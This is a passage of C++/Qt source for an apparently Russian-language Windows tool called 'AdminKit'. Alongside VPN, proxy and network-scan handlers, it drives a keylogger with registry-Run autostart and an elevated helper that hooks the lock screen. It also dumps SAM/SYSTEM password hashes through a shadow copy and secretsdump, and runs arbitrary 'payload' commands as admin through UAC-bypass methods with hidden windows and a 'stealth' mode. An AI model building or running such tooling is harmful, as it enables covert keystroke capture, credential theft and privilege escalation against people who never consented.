            if (!vm.stopZapret(&err)) vpnLog(QStringLiteral("[-] %1").arg(err));
        } else if (!vm.startZapret(&err)) {
            vpnLog(QStringLiteral("[-] %1").arg(err));
        }
        break;

    case 1: {
        const QString uri = vpnUri_->text().trimmed();
        if (uri.isEmpty()) {
            vpnLog(QStringLiteral("[-] Вставьте ссылку сервера"));
            break;
        }
        QSettings().setValue(QStringLiteral("vpn/uri"), uri);
        if (!vm.startProxyFromUri(uri, &err))
            vpnLog(QStringLiteral("[-] %1").arg(err));
        break;
    }

    case 2: {
        QSettings st;
        st.setValue(QStringLiteral("vpn/host"), vpnHost_->text());
        st.setValue(QStringLiteral("vpn/port"), vpnPort_->text());
        st.setValue(QStringLiteral("vpn/user"), vpnUser_->text());
        if (!vm.startPlainProxy(vpnProxyType_->currentText(), vpnHost_->text(),
                                vpnPort_->text().toInt(), vpnUser_->text(),
                                vpnPass_->text(), &err))
            vpnLog(QStringLiteral("[-] %1").arg(err));
        break;
    }

    case 3: {
        const int idx = vpnServers_->currentIndex();
        const QList<ProxyServer> list = vm.subscriptionServers();
        if (idx < 0 || idx >= list.size()) {
            vpnLog(QStringLiteral("[-] Сначала загрузите подписку и выберите сервер"));
            break;
        }
        if (!vm.startProxyFromServer(list.at(idx), &err))
            vpnLog(QStringLiteral("[-] %1").arg(err));
        break;
    }
    default:
        break;
    }
    vpnRefreshState();
}

void MainWindow::vpnDisconnect()
{
    VpnManager::instance().disconnectAll();
    vpnLog(QStringLiteral("[*] Всё отключено"));
    vpnRefreshState();
}

void MainWindow::vpnLoadSubscription()
{
    const QString url = vpnSubUrl_->text().trimmed();
    if (url.isEmpty()) {
        vpnLog(QStringLiteral("[-] Укажите URL подписки"));
        return;
    }
    QSettings().setValue(QStringLiteral("vpn/subUrl"), url);
    vpnServers_->clear();
    VpnManager::instance().fetchSubscription(url);
}

void MainWindow::vpnSubReady(int count)
{
    const QList<ProxyServer> list = VpnManager::instance().subscriptionServers();
    vpnServers_->clear();
    for (const ProxyServer &s : list) {
        vpnServers_->addItem(QStringLiteral("%1  ·  %2:%3  [%4]")
                                 .arg(s.name).arg(s.host).arg(s.port).arg(s.type));
    }
    vpnLog(QStringLiteral("[+] Загружено серверов: %1").arg(count));
}

void MainWindow::vpnSubFailed(const QString &error)
{
    vpnLog(QStringLiteral("[-] Подписка: %1").arg(error));
}

void MainWindow::vpnLog(const QString &line)
{
    if (!vpnLogView_) return;
    vpnLogView_->appendPlainText(QDateTime::currentDateTime().toString("HH:mm:ss ") + line);
    vpnLogView_->moveCursor(QTextCursor::End);
}

void MainWindow::vpnRefreshState()
{
    if (!vpnStatus_) return;
    const VpnManager &vm = VpnManager::instance();
    const bool on = vm.mode() != VpnManager::Mode::Off;
    vpnStatus_->setText(vm.statusText());
    setLabelRole(vpnStatus_, on ? "ok" : "hint");

    if (vpnChip_)
    {
        vpnChip_->setText(on ? QStringLiteral("VPN: включён")
                             : QStringLiteral("VPN: выкл"));
        setChipState(vpnChip_, on ? "good" : "idle");
    }
}

void MainWindow::toggleStealth(bool on)
{
    setStealth(on);
}

void MainWindow::setStealth(bool on)
{
    Stealth::instance().setEnabled(on);
    if (stealthCheck_ && stealthCheck_->isChecked() != on)
    {
        QSignalBlocker block(stealthCheck_);
        stealthCheck_->setChecked(on);
    }
    refreshStealthState();
}

bool MainWindow::stealthActive() const
{
    return Stealth::instance().enabled();
}

void MainWindow::refreshStealthState()
{
    const bool on = Stealth::instance().enabled();
    if (stealthLabel_)
    {
        stealthLabel_->setText(Stealth::instance().status());
        setLabelRole(stealthLabel_, on ? "ok" : "hint");
    }
    if (stealthChip_)
    {
        stealthChip_->setText(on ? QStringLiteral("Невидимость: вкл")
                                 : QStringLiteral("Невидимость: выкл"));
        setChipState(stealthChip_, on ? "good" : "idle");
    }
}

// Цветная строка журнала: префикс задаёт тон.
void MainWindow::appendLog(const QString &text)
{
    if (!log_)
        return;

    QString color = QStringLiteral("#c3c8d2");
    QString body = text;
    if (text.startsWith(QLatin1String("[+]")))
        color = QStringLiteral("#5fd39a");
    else if (text.startsWith(QLatin1String("[-]")))
        color = QStringLiteral("#ef8f8f");
    else if (text.startsWith(QLatin1String("[*]")))
        color = QStringLiteral("#7fb0ef");
    else if (text.startsWith(QLatin1String("     (")))
        color = QStringLiteral("#6f7480");

    body.replace(QLatin1Char('&'), QLatin1String("&amp;"));
    body.replace(QLatin1Char('<'), QLatin1String("&lt;"));
    body.replace(QLatin1Char('>'), QLatin1String("&gt;"));
    body.replace(QLatin1Char(' '), QLatin1String("&nbsp;"));

    const QString stamp = QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss"));
    log_->append(QStringLiteral(
        "<span style=\"color:#4a4f59;\">%1</span>"
        "&nbsp;<span style=\"color:%2; white-space:pre;\">%3</span>")
        .arg(stamp, color, body));
    log_->moveCursor(QTextCursor::End);
}

// ---------------------------------------------------------------------------
// Кейлоггер
// ---------------------------------------------------------------------------
void MainWindow::keylogRefreshState()
{
    if (!keylogBtn_ || !keylogStatus_)
        return;

    const bool on = KeyLog::running();
    keylogBtn_->setText(on ? QStringLiteral("Остановить")
                           : QStringLiteral("Запустить"));
    keylogBtn_->setProperty("accent", on ? "danger" : "primary");
    keylogBtn_->style()->unpolish(keylogBtn_);
    keylogBtn_->style()->polish(keylogBtn_);

    if (on)
    {
        const QString path = KeyLog::activePath();
        QString sec = KeyLog::secureHookStatus();

        // Помощник запущен, но ещё не отметился: показываем прогресс,
        // а не «нужен админ».
        if (keylogHelperTried_ && !KeyLog::secureHelperReady() &&
            KeyLog::secureHookState() == KeyLog::SecureHook::NotElevated)
        {
            const qint64 dt = QDateTime::currentMSecsSinceEpoch() - keylogHelperTriedAt_;
            sec = dt < 15000
                      ? QStringLiteral("экран блокировки: поднимаю помощника…")
                      : QStringLiteral("экран блокировки: повышение недоступно — "
                                       "нужен перелогин");
        }

        keylogStatus_->setText(sec.isEmpty()
            ? QStringLiteral("● Пишу в %1").arg(path)
            : QStringLiteral("● Пишу в %1  ·  %2").arg(path, sec));
        setLabelRole(keylogStatus_, "ok");
        if (keylogPath_ && !keylogPath_->hasFocus() && !path.isEmpty())
            keylogPath_->setText(path);
    }
    else
    {
        keylogStatus_->setText(QStringLiteral("○ Остановлен"));
        setLabelRole(keylogStatus_, "hint");
    }

    // живой индикатор нажатий
    if (keylogLive_)
    {
        const QString keys = KeyLog::recentKeys(120);
        keylogLive_->setText(keys.isEmpty() ? QStringLiteral("—") : keys);
    }
    if (keylogMods_)
    {
        const QString mods = on ? KeyLog::modifiersDown() : QString();
        keylogMods_->setText(mods.isEmpty()
            ? QStringLiteral("Зажато: —")
            : QStringLiteral("Зажато: %1").arg(mods));
    }
}

void MainWindow::keylogToggle()
{
    if (KeyLog::running())
    {
        KeyLog::stop();
        keylogRefreshState();
        return;
    }

    QString path = keylogPath_ ? keylogPath_->text().trimmed() : QString();
    if (path.isEmpty())
        path = KeyLog::defaultPath();

    QString error;
    if (!KeyLog::start(path, false, &error,
                       keylogLogMods_ && keylogLogMods_->isChecked()))
    {
        // никаких диалогов: причина уходит в строку статуса
        keylogStatus_->setText(error);
        setLabelRole(keylogStatus_, "bad");
        return;
    }
    keylogRefreshState();

    // Штатный хук на Winlogon требует прав. Если их нет — поднимаем
    // повышенного помощника через тот же байпас, что и «Запуск от админа».
    keylogHelperTried_ = false;
    QTimer::singleShot(900, this, [this] {
        if (!KeyLog::running())
            return;
        const KeyLog::SecureHook st = KeyLog::secureHookState();
        if (st == KeyLog::SecureHook::NotElevated || st == KeyLog::SecureHook::Failed)
            startSecureHelper();
        keylogRefreshState();
    });
}

void MainWindow::startSecureHelper()
{
    if (!elevator_ || keylogHelperTried_)
        return;
    const QString log = KeyLog::activePath();
    const QString ev = KeyLog::stopEventName();
    if (log.isEmpty() || ev.isEmpty())
        return;

    keylogHelperTried_ = true;
    keylogHelperTriedAt_ = QDateTime::currentMSecsSinceEpoch();

    const QString cmd = QStringLiteral("\"%1\" --keylog-secure \"%2\" \"%3\" %4")
                            .arg(QCoreApplication::applicationFilePath(),
                                 log, ev)
                            .arg(QCoreApplication::applicationPid());

    // interactive=true = helper «spawn»: запустить и сразу вернуть управление
    elevator_->runAsync(UacMethod::Auto, cmd, true);
}

void MainWindow::keylogBrowse()
{
    const QString start = keylogPath_ ? keylogPath_->text() : KeyLog::defaultPath();
    const QString file = QFileDialog::getSaveFileName(
        this, QStringLiteral("Файл лога"), start,
        QStringLiteral("Текст (*.txt *.log);;Все файлы (*)"));
    if (!file.isEmpty() && keylogPath_)
        keylogPath_->setText(file);
}

void MainWindow::keylogOpen()
{
    QString path = KeyLog::running() ? KeyLog::activePath() : QString();
    if (path.isEmpty() && keylogPath_)
        path = keylogPath_->text().trimmed();
    if (path.isEmpty())
        path = KeyLog::defaultPath();

    if (!QFile::exists(path))
    {
        keylogStatus_->setText(QStringLiteral("Файла пока нет: %1").arg(path));
        setLabelRole(keylogStatus_, "warn");
        return;
    }
    QDesktopServices::openUrl(QUrl::fromLocalFile(path));
}

void MainWindow::keylogClear()
{
    QString path = KeyLog::running() ? KeyLog::activePath() : QString();
    if (path.isEmpty() && keylogPath_)
        path = keylogPath_->text().trimmed();
    if (path.isEmpty())
        return;

    // без диалога: обнуляем и пишем результат в статус
    const bool ok = KeyLog::clearLog(path);
    keylogStatus_->setText(ok
        ? QStringLiteral("Лог обнулён: %1").arg(path)
        : QStringLiteral("Не удалось обнулить: %1").arg(path));
    setLabelRole(keylogStatus_, ok ? "ok" : "bad");
    keylogRefreshState();
}

void MainWindow::keylogAutostartToggled(bool on)
{
    QString path = keylogPath_ ? keylogPath_->text().trimmed() : QString();
    if (path.isEmpty())
        path = KeyLog::defaultPath();

    if (!KeyLog::setAutostart(on, path))
    {
        if (keylogStatus_)
        {
            keylogStatus_->setText(
                QStringLiteral("Автозапуск не изменился: HKCU\\...\\Run недоступен"));
            setLabelRole(keylogStatus_, "bad");
        }
        if (keylogAuto_)
        {
            QSignalBlocker block(keylogAuto_);
            keylogAuto_->setChecked(!on);
        }
        return;
    }

    if (keylogStatus_)
    {
        keylogStatus_->setText(on
            ? QStringLiteral("Автозапуск включён: AdminKit --keylog")
            : QStringLiteral("Автозапуск выключен"));
        setLabelRole(keylogStatus_, on ? "ok" : "hint");
    }
}

void MainWindow::keylogModifiersToggled(bool on)
{
    KeyLog::setLogModifiers(on);
}

// ---------------------------------------------------------------------------
// SAM -> хеши
// ---------------------------------------------------------------------------
void MainWindow::samDumpNow()
{
    if (samBusy_)
        return;

    // Тихое повышение через помощника в этой сессии не даёт HIGH (AppInfo
    // исчерпан, LinkedToken мёртв). Если процесс уже HIGH — работаем на месте,
    // иначе сразу идём через UAC: один запрос вместо бессмысленного ожидания.
    if (!SamDump::elevated())
    {
        samDumpWithUac();
        return;
    }

    samBusy_ = true;

    const QString dir = SamDump::defaultOutDir();
    const QString self = QCoreApplication::applicationFilePath();

    samOut_->setPlainText(QStringLiteral("Работаю: теневая копия → SAM/SYSTEM → secretsdump..."));
    samStatus_->setText(QStringLiteral("снимаю…"));
    setLabelRole(samStatus_, "hint");

    QPointer<MainWindow> guard(this);

    std::thread([guard, dir] {
        QString err;
        const QString rep = SamDump::run(dir, &err);
        const bool ok = !rep.isEmpty();
        const QString text = ok ? rep : QStringLiteral("[-] ") + err;

        if (!guard)
            return;

        QMetaObject::invokeMethod(guard, [guard, ok, text, dir] {
            if (!guard)
                return;
            guard->samBusy_ = false;
            guard->samOut_->setPlainText(text);
            guard->samStatus_->setText(
                ok ? QStringLiteral("готово: hashes.txt в %1").arg(QDir::toNativeSeparators(dir))
                   : QStringLiteral("не вышло — текст ошибки выше"));
            MainWindow::setLabelRole(guard->samStatus_, ok ? "ok" : "bad");
        }, Qt::QueuedConnection);
    }).detach();
}

void MainWindow::samOpenFolder()
{
    const QString dir = SamDump::defaultOutDir();
    QDir().mkpath(dir);
    QDesktopServices::openUrl(QUrl::fromLocalFile(dir));
}

// Один видимый запрос UAC: гарантированно даёт HIGH, без AppInfo и помощника.
void MainWindow::samDumpWithUac()
{
    if (samBusy_)
        return;

    const QString dir = SamDump::defaultOutDir();
    QDir().mkpath(dir);
    // чистим прошлый результат, иначе поллер поймает старый done.txt
    for (const QString &leaf : {QStringLiteral("/hashes.txt"),
                                QStringLiteral("/report.txt"),
                                QStringLiteral("/done.txt"),
                                QStringLiteral("/started.txt")})
        QFile::remove(dir + leaf);

    const QString exePath = QCoreApplication::applicationFilePath();
    const QString args = QStringLiteral("--sam-dump \"%1\"").arg(QDir::toNativeSeparators(dir));

    const INT_PTR rc = reinterpret_cast<INT_PTR>(
        ShellExecuteW(nullptr, L"runas", exePath.toStdWString().c_str(),
                      args.toStdWString().c_str(), nullptr, SW_HIDE));

    if (rc <= 32)
    {
        samStatus_->setText(rc == 1223
            ? QStringLiteral("UAC отменён")
            : QStringLiteral("не удалось запустить с UAC (код %1)").arg(rc));
        setLabelRole(samStatus_, "bad");
        return;
    }

    samBusy_ = true;
    samStartedAt_ = QDateTime::currentMSecsSinceEpoch();
    samOut_->setPlainText(QStringLiteral("Запущено с правами. Жду результат..."));
    samStatus_->setText(QStringLiteral("работает повышенный экземпляр…"));
    setLabelRole(samStatus_, "hint");

    QTimer *poll = new QTimer(this);
    poll->setInterval(700);
    connect(poll, &QTimer::timeout, this, [this, poll, dir] {
        const QString doneFile = dir + QStringLiteral("/done.txt");
        const QFileInfo done(doneFile);

        if (!done.exists())
        {
            if (QDateTime::currentMSecsSinceEpoch() - samStartedAt_ > 90000)
            {
                poll->stop();
                poll->deleteLater();
                samBusy_ = false;
                const bool started = QFile::exists(dir + QStringLiteral("/started.txt"));
                samStatus_->setText(started
                    ? QStringLiteral("повышенный экземпляр начал, но не закончил за 90 с")
                    : QStringLiteral("повышенный экземпляр не стартовал (UAC отклонён?)"));
                setLabelRole(samStatus_, "bad");
            }
            return;
        }

        poll->stop();
        poll->deleteLater();
        samBusy_ = false;

        QFile f(dir + QStringLiteral("/report.txt"));
        QString text;
        if (f.open(QIODevice::ReadOnly))
        {
            text = QString::fromUtf8(f.readAll());
            f.close();
        }
        samOut_->setPlainText(text.isEmpty() ? QStringLiteral("отчёт пуст") : text);

        bool ok = false;
        if (QFile g(doneFile); g.open(QIODevice::ReadOnly))
        {
            ok = (g.readAll().trimmed() == QByteArrayLiteral("0"));
            g.close();
        }
        samStatus_->setText(ok
            ? QStringLiteral("готово: hashes.txt в %1").arg(QDir::toNativeSeparators(dir))
            : QStringLiteral("не вышло — текст ошибки выше"));
        setLabelRole(samStatus_, ok ? "ok" : "bad");
    });
    poll->start();
}

void MainWindow::runAdminCmd()
{
    QString cmd = cmdCombo_->currentText().trimmed();
    if (cmd.isEmpty())
    {
        cmd = QStringLiteral("C:\\Windows\\System32\\cmd.exe");
        cmdCombo_->setCurrentText(cmd);
    }
    appendLog(QStringLiteral("[*] Запускаю от админа: %1").arg(cmd));
    appendLog(QStringLiteral("     (способ: %1)").arg(methodCombo_->currentText()));

    // Запоминаем историю (без дублей), максимум 12 записей.
    const int existing = cmdCombo_->findText(cmd);
    if (existing >= 0)
        cmdCombo_->removeItem(existing);
    cmdCombo_->insertItem(0, cmd);
    while (cmdCombo_->count() > 12)
        cmdCombo_->removeItem(cmdCombo_->count() - 1);
    cmdCombo_->setCurrentText(cmd);

    // Интерактивная оболочка — собственное окно, не ждём завершения.
    bool interactive = (cmd.compare(QStringLiteral("C:\\Windows\\System32\\cmd.exe"), Qt::CaseInsensitive) == 0
                        || cmd.compare(QStringLiteral("cmd.exe"), Qt::CaseInsensitive) == 0
                        || cmd.compare(QStringLiteral("powershell.exe"), Qt::CaseInsensitive) == 0);
    elevator_->runAsync(selectedMethod(), cmd, interactive);
}

void MainWindow::runAdminPayload()
{
    QString p = payloadLine_->text().trimmed();
    if (p.isEmpty())
    {
        QMessageBox::information(this, QStringLiteral("AdminKit"),
                                 QStringLiteral("Введите команду для payload."));
        return;
    }
    // Обёртка в cmd.exe /c — поддержка конвейеров, перенаправлений, встроенных команд.
    QString cmd = QStringLiteral("cmd.exe /c ") + p;
    appendLog(QStringLiteral("[*] Payload: %1").arg(p));
    appendLog(QStringLiteral("     (способ: %1)").arg(methodCombo_->currentText()));
    elevator_->runAsync(selectedMethod(), cmd, false);
}

void MainWindow::stopHelper()
{
    if (elevator_)
    {
        appendLog(QStringLiteral("[*] Останавливаю повышенного помощника..."));
        elevator_->stopHelper();
    }
}

void MainWindow::refreshHelperState()
{
    if (!elevator_) return;
    const bool alive = elevator_->helperAlive();
    if (helperLabel_)
    {
        helperLabel_->setText(alive
            ? QStringLiteral("Помощник: жив — держит HIGH-токен")
            : QStringLiteral("Помощник: не запущен"));
        setLabelRole(helperLabel_, alive ? "ok" : "bad");
    }
    if (helperChip_)
    {
        helperChip_->setText(alive ? QStringLiteral("Помощник: HIGH")
                                   : QStringLiteral("Помощник: нет"));
        setChipState(helperChip_, alive ? "good" : "bad");
    }
}

void MainWindow::logResult(bool ok, QString detail)
{
    appendLog(ok ? QStringLiteral("[+] OK — %1").arg(detail)
                 : QStringLiteral("[-] Не удалось — %1").arg(detail));
}

void MainWindow::refreshSysinfo()
{
    const QString level = SysInfo::integrityLevel();
    const bool elevated = SysInfo::isElevated();

    statusLabel_->setText(QStringLiteral("Integrity: %1%2")
                              .arg(level)
                              .arg(elevated ? QStringLiteral(" / elevated") : QStringLiteral("")));
    setLabelRole(statusLabel_, elevated ? "ok" : "warn");

    if (integrityChip_)
    {
        integrityChip_->setText(QStringLiteral("Integrity: %1").arg(level));
        setChipState(integrityChip_, elevated ? "good"
                                  : level.contains(QLatin1String("High")) ? "warn" : "bad");
    }

    sysout_->setPlainText(SysInfo::buildReport());
}

void MainWindow::openSystem32()
{
    QDesktopServices::openUrl(QUrl::fromLocalFile(QStringLiteral("C:/Windows/System32")));
}

void MainWindow::openControlPanel()
{
    QProcess::startDetached(QStringLiteral("control.exe"), {});
}

void MainWindow::openTemp()
{
    QDesktopServices::openUrl(QUrl::fromLocalFile(QDir::temp().absolutePath()));
}

UacMethod MainWindow::selectedMethod() const
{
    if (!methodCombo_)
        return UacMethod::Auto;
    const int idx = methodCombo_->currentIndex();
    if (idx <= 0)
        return UacMethod::Auto;
    return uacMethodFromKey(methodCombo_->itemData(idx).toString());
}

void MainWindow::netScan()
{
    QApplication::setOverrideCursor(Qt::WaitCursor);
    const NetDiag::Report r = NetDiag::scan();
    QApplication::restoreOverrideCursor();

    netReportCache_ = r.raw;
    if (!r.suspicious.isEmpty())
    {
        netReportCache_ += QStringLiteral("\n=== ПОДОЗРИТЕЛЬНОЕ ===\n");
        for (const QString &s : r.suspicious)
            netReportCache_ += QStringLiteral("! %1\n").arg(s);
    }

    netOut_->setPlainText(netReportCache_);

    if (NetDiag::hasSuspicious(r))
    {
        netVerdict_->setText(
            QStringLiteral("Найдено подозрительное: %1. Смотри блок ниже и отчёт.")
                .arg(r.suspicious.size()));
        setLabelRole(netVerdict_, "warn");
    }
    else
    {
        netVerdict_->setText(
            QStringLiteral("Явного блокировщика не найдено. Проверь прокси и hosts в отчёте."));
        setLabelRole(netVerdict_, "ok");
    }
}

void MainWindow::netResetProxy()
{
    const QString res = NetDiag::resetUserProxy();
    netVerdict_->setText(res);
    setLabelRole(netVerdict_, "ok");
    appendLog(res);
    netScan();
}

void MainWindow::netSaveReport()
{
    if (netReportCache_.isEmpty())
    {
        QMessageBox::information(this, QStringLiteral("Отчёт"),
                                 QStringLiteral("Сначала выполни сканирование."));
        return;
    }
    const QString path = QFileDialog::getSaveFileName(
        this, QStringLiteral("Сохранить отчёт"),
        QStringLiteral("net_report.txt"),
        QStringLiteral("Текст (*.txt)"));
    if (path.isEmpty())
        return;
    QFile f(path);
    if (!f.open(QIODevice::WriteOnly | QIODevice::Text))
    {
        QMessageBox::warning(this, QStringLiteral("Отчёт"),
                             QStringLiteral("Не удалось записать файл."));
        return;
    }
    QTextStream ts(&f);
    ts << netReportCache_;
    f.close();
    QMessageBox::information(this, QStringLiteral("Отчёт"),
                             QStringLiteral("Сохранено: %1").arg(path));
}
